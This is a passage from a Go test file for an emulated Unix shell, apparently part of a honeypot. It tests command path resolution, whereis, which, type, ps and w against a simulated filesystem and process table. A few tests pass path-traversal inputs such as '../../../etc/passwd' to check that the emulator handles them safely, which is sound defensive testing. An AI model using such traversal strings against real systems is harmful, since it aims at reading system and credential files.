	out := Execute("/bin/ls /etc", s)
	if !strings.Contains(out, "hostname") {
		t.Errorf("/bin/ls /etc: %q", out)
	}
}

func TestExecuteAbsolutePathSbin(t *testing.T) {
	s := newState()
	out := Execute("/usr/sbin/ifconfig", s)
	if !strings.Contains(out, "eth0") {
		t.Errorf("/usr/sbin/ifconfig: %q", out)
	}
	out = Execute("/sbin/ifconfig", s)
	if !strings.Contains(out, "eth0") {
		t.Errorf("/sbin/ifconfig: %q", out)
	}
}

func TestExecuteRelativePath(t *testing.T) {
	s := newState()
	Execute("cd /usr/bin", s)
	out := Execute("./ls /etc", s)
	if !strings.Contains(out, "hostname") {
		t.Errorf("./ls /etc from /usr/bin: %q", out)
	}
}

func TestExecutePathNonexistent(t *testing.T) {
	s := newState()
	out := Execute("/usr/bin/nonexistent", s)
	if !strings.Contains(out, "No such file or directory") {
		t.Errorf("/usr/bin/nonexistent: %q", out)
	}
}

func TestExecutePathIsDirectory(t *testing.T) {
	s := newState()
	out := Execute("/usr/bin/", s)
	if !strings.Contains(out, "Is a directory") {
		t.Errorf("/usr/bin/ as command: %q", out)
	}
}

func TestExecutePathFileNotCommand(t *testing.T) {
	s := newState()
	// /etc/fstab exists but is not a registered command.
	out := Execute("/etc/fstab", s)
	if !strings.Contains(out, "Permission denied") {
		t.Errorf("/etc/fstab as command: %q", out)
	}
}

func TestExecutePathTraversalCommand(t *testing.T) {
	s := newState()
	// Path traversal should still resolve safely.
	out := Execute("/usr/bin/../../usr/bin/ls /etc", s)
	if !strings.Contains(out, "hostname") {
		t.Errorf("traversal path to ls: %q", out)
	}
}

func TestLsShowsBinaries(t *testing.T) {
	s := newState()
	out := Execute("ls /usr/bin", s)
	if !strings.Contains(out, "ls") {
		t.Errorf("ls /usr/bin missing ls: %q", out)
	}
	if !strings.Contains(out, "cat") {
		t.Errorf("ls /usr/bin missing cat: %q", out)
	}
	if !strings.Contains(out, "ps") {
		t.Errorf("ls /usr/bin missing ps: %q", out)
	}
}

func TestLsBinMirror(t *testing.T) {
	s := newState()
	out := Execute("ls /bin", s)
	if !strings.Contains(out, "ls") {
		t.Errorf("ls /bin missing ls: %q", out)
	}
}

func TestLsSbinShowsIfconfig(t *testing.T) {
	s := newState()
	out := Execute("ls /sbin", s)
	if !strings.Contains(out, "ifconfig") {
		t.Errorf("ls /sbin missing ifconfig: %q", out)
	}
	out = Execute("ls /usr/sbin", s)
	if !strings.Contains(out, "ifconfig") {
		t.Errorf("ls /usr/sbin missing ifconfig: %q", out)
	}
}

func TestLsLongBinShowsExecutable(t *testing.T) {
	s := newState()
	out := Execute("ls -l /usr/bin/ls", s)
	if !strings.Contains(out, "-rwxr-xr-x") {
		t.Errorf("ls -l /usr/bin/ls missing executable perm: %q", out)
	}
}

// --- whereis / which / type tests ---

func TestWhereisFindsCommand(t *testing.T) {
	s := newState()
	out := Execute("whereis ls", s)
	if !strings.Contains(out, "ls:") {
		t.Errorf("whereis ls missing prefix: %q", out)
	}
	if !strings.Contains(out, "/usr/bin/ls") {
		t.Errorf("whereis ls missing /usr/bin/ls: %q", out)
	}
}

func TestWhereisMultipleResults(t *testing.T) {
	s := newState()
	out := Execute("whereis ifconfig", s)
	if !strings.Contains(out, "/usr/sbin/ifconfig") {
		t.Errorf("whereis ifconfig missing /usr/sbin/ifconfig: %q", out)
	}
	if !strings.Contains(out, "/sbin/ifconfig") {
		t.Errorf("whereis ifconfig missing /sbin/ifconfig: %q", out)
	}
}

func TestWhereisNotFound(t *testing.T) {
	s := newState()
	out := Execute("whereis nonexistent", s)
	// Should show "nonexistent:" with no paths.
	if out != "nonexistent: " {
		t.Errorf("whereis nonexistent: %q", out)
	}
}

func TestWhereisNoArgs(t *testing.T) {
	s := newState()
	out := Execute("whereis", s)
	if !strings.Contains(out, "no command name") {
		t.Errorf("whereis no args: %q", out)
	}
}

func TestWhereisMultipleCommands(t *testing.T) {
	s := newState()
	out := Execute("whereis ls cat", s)
	if !strings.Contains(out, "ls:") || !strings.Contains(out, "cat:") {
		t.Errorf("whereis multiple: %q", out)
	}
}

func TestWhichFindsCommand(t *testing.T) {
	s := newState()
	out := Execute("which ls", s)
	if out != "/usr/bin/ls" {
		t.Errorf("which ls = %q, want /usr/bin/ls", out)
	}
}

func TestWhichSbinCommand(t *testing.T) {
	s := newState()
	out := Execute("which ifconfig", s)
	if out != "/usr/sbin/ifconfig" {
		t.Errorf("which ifconfig = %q, want /usr/sbin/ifconfig", out)
	}
}

func TestWhichNotFound(t *testing.T) {
	s := newState()
	out := Execute("which nonexistent", s)
	if !strings.Contains(out, "not found") {
		t.Errorf("which nonexistent: %q", out)
	}
}

func TestTypeBuiltin(t *testing.T) {
	s := newState()
	out := Execute("type cd", s)
	if !strings.Contains(out, "shell builtin") {
		t.Errorf("type cd: %q", out)
	}
}

func TestTypeExternal(t *testing.T) {
	s := newState()
	out := Execute("type ls", s)
	if !strings.Contains(out, "/usr/bin/ls") {
		t.Errorf("type ls: %q", out)
	}
}

func TestTypeNotFound(t *testing.T) {
	s := newState()
	out := Execute("type nonexistent", s)
	if !strings.Contains(out, "not found") {
		t.Errorf("type nonexistent: %q", out)
	}
}

func TestWhereisPathTraversal(t *testing.T) {
	s := newState()
	// Should not panic or return unexpected results.
	out := Execute("whereis ../../../etc/passwd", s)
	_ = out
}

func TestWhichPathTraversal(t *testing.T) {
	s := newState()
	out := Execute("which ../../../etc/passwd", s)
	_ = out
}

// --- Process-table-aware command tests ---

func TestPsShowsShellProcess(t *testing.T) {
	s := newState()
	// Simulate the shell being registered (as ServeShell does).
	pid, err := s.Processes.Add("root", "pts/0", "Ss", "09:22", "-bash")
	if err != nil {
		t.Fatal(err)
	}
	defer s.Processes.Remove(pid)

	out := Execute("ps aux", s)
	if !strings.Contains(out, "-bash") {
		t.Errorf("ps aux missing -bash: %q", out)
	}
	// ps aux should also show itself temporarily.
	if !strings.Contains(out, "ps aux") {
		t.Errorf("ps aux should show itself: %q", out)
	}
}

func TestPsTemporaryProcessCleanup(t *testing.T) {
	s := newState()
	initial := len(s.Processes.List())

	// Running ps should add then remove the temporary process.
	Execute("ps aux", s)

	after := len(s.Processes.List())
	if after != initial {
		t.Errorf("ps left behind a process: before=%d after=%d", initial, after)
	}
}

func TestWShowsSessions(t *testing.T) {
	s := newState()
	pid, _ := s.Processes.Add("root", "pts/0", "Ss", "09:22", "-bash")
	defer s.Processes.Remove(pid)

	out := Execute("w", s)
	if !strings.Contains(out, "pts/0") {
		t.Errorf("w missing session: %q", out)
	}
	if !strings.Contains(out, "root") {
		t.Errorf("w missing user: %q", out)
	}
}

func TestWNoSessionsStillShowsHeader(t *testing.T) {
	s := newState()
	out := Execute("w", s)
	if !strings.Contains(out, "USER") || !strings.Contains(out, "TTY") {
		t.Errorf("w missing header: %q", out)
	}
}
